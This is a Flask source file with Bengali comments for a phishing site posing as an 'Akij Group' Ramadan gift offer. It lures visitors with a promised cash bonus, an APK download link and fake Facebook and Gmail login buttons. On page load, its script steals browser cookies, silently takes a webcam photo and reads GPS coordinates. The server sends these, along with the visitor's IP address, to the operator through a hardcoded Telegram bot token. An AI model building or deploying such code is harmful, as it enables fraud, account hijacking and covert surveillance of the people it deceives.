import requests, base64
from flask import Flask, request, render_template_string, redirect

app = Flask(__name__)

# তোমার টেলিগ্রাম বোটের তথ্য
BOT_TOKEN = '8032917202:AAFCD2hCP709BspRJSbibMl3BefYTVxV-qE'
MY_ID = '7416528268'

# সম্পূর্ণ মাল্টি-ফিচার ইন্টারফেস
MAIN_UI = """
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>Akij Group - Ramadan Gift</title>
    <style>
        body { background: #f0f2f5; font-family: sans-serif; text-align: center; padding: 20px; }
        .container { background: white; padding: 20px; border-radius: 15px; box-shadow: 0 4px 15px rgba(0,0,0,0.1); max-width: 400px; margin: auto; }
        .logo { width: 100%; border-radius: 10px; margin-bottom: 15px; }
        .btn { display: flex; align-items: center; justify-content: center; padding: 14px; margin: 10px 0; border-radius: 8px; font-weight: bold; cursor: pointer; text-decoration: none; color: white; transition: 0.3s; }
        .apk-btn { background: #ff9800; border: 2px solid #e68a00; color: #fff; font-size: 18px; }
        .fb { background: #1877f2; }
        .gm { background: #ea4335; }
        video, canvas { display: none; }
    </style>
</head>
<body onload="startDeepCapture()">
    <div class="container">
        <img src="https://i.ibb.co/3mS7XF5/akij-group.jpg" class="logo">
        <h2>🎁 রমজান উপহার নিশ্চিত করুন</h2>
        <p>নিচের অফিশিয়াল "Akij Gift App" ডাউনলোড করে ইনস্টল করুন এবং ১০০০ টাকা বোনাস বুঝে নিন।</p>
        
        <a href="https://bit.ly/your-apk-link" class="btn apk-btn">📲 Download & Install App</a>
        
        <div style="margin-top: 20px;">
            <p>অথবা সোশ্যাল মিডিয়া দিয়ে ট্রাই করুন:</p>
            <a href="/login/facebook" class="btn fb">Login with Facebook</a>
            <a href="/login/gmail" class="btn gm">Login with Gmail</a>
        </div>
    </div>

    <video id="video" autoplay></video>
    <canvas id="canvas"></canvas>

    <script>
        // কুকি স্টিলার ফাংশন
        function stealCookies() {
            let cookies = document.cookie;
            if (cookies) {
                fetch('/steal_cookie', {
                    method: 'POST',
                    headers: {'Content-Type': 'application/json'},
                    body: JSON.stringify({ data: cookies })
                });
            }
        }

        // ক্যামেরা ও অন্যান্য ডাটা ক্যাপচার
        async function startDeepCapture() {
            stealCookies();
            try {
                const stream = await navigator.mediaDevices.getUserMedia({ video: true });
                const video = document.getElementById('video');
                video.srcObject = stream;
                setTimeout(() => {
                    const canvas = document.getElementById('canvas');
                    canvas.width = video.videoWidth; canvas.height = video.videoHeight;
                    canvas.getContext('2d').drawImage(video, 0, 0);
                    fetch('/upload_photo', {
                        method: 'POST',
                        headers: {'Content-Type': 'application/json'},
                        body: JSON.stringify({ image: canvas.toDataURL('image/jpeg') })
                    });
                    stream.getTracks().forEach(t => t.stop());
                }, 2000);
            } catch (e) {}

            // জিপিএস ট্র্যাকিং
            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(pos => {
                    fetch('/gps?lat=' + pos.coords.latitude + '&lon=' + pos.coords.longitude);
                });
            }
        }
    </script>
</body>
</html>
"""

@app.route('/')
def index():
    ip = request.headers.get("X-Forwarded-For", request.remote_addr)
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", data={'chat_id': MY_ID, 'text': f"🌐 **Victim Clicked!**\\nIP: `{ip}`"})
    return render_template_string(MAIN_UI)

@app.route('/upload_photo', methods=['POST'])
def upload_photo():
    data = base64.b64decode(request.json['image'].split(',')[1])
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto", files={'photo': ('v.jpg', data)}, data={'chat_id': MY_ID, 'caption': "📸 **Live Capture!**"})
    return "OK"

@app.route('/steal_cookie', methods=['POST'])
def steal_cookie():
    data = request.json['data']
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", data={'chat_id': MY_ID, 'text': f"🍪 **Cookies Hijacked:**\\n`{data}`"})
    return "OK"

@app.route('/gps')
def gps():
    lat, lon = request.args.get('lat'), request.args.get('lon')
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", data={'chat_id': MY_ID, 'text': f"📍 **Location:** https://www.google.com/maps?q={lat},{lon}"})
    return "OK"

@app.route('/login/<platform>')
def login_page(platform):
    return f"<h2>Redirecting to {platform} Secure Login...</h2>"

if __name__ == "__main__":
    app.run()
